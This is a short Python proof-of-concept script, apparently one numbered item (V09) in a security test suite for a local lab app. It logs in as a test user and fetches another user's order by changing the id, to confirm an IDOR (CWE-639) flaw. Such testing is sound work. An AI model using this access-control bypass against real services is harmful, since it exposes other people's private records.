"""PoC V09 - IDOR (CWE-639). Read another user's order by changing the id."""
import os
import sys

import requests

BASE = os.environ.get("BASE_URL", "http://127.0.0.1:5000")


def run(base: str = BASE) -> bool:
    # alice (user id 1) authenticates, then requests order id 2 (bob's).
    tok = requests.post(f"{base}/api/login",
                        json={"username": "alice", "password": "Alice#2024"},
                        timeout=5).json()["token"]
    h = {"Authorization": f"Bearer {tok}"}
    r = requests.get(f"{base}/api/orders/2", headers=h, timeout=5)
    print(f"[V09] alice GET /api/orders/2 -> {r.status_code} {r.text.strip()}")
    ok = r.status_code == 200 and r.json().get("order", {}).get("user_id") == 2
    verdict = "VULNERABLE - read another user order" if ok else "blocked"
    print(f"[V09] RESULT: {verdict}")
    return ok


if __name__ == "__main__":
    sys.exit(0 if run() else 1)
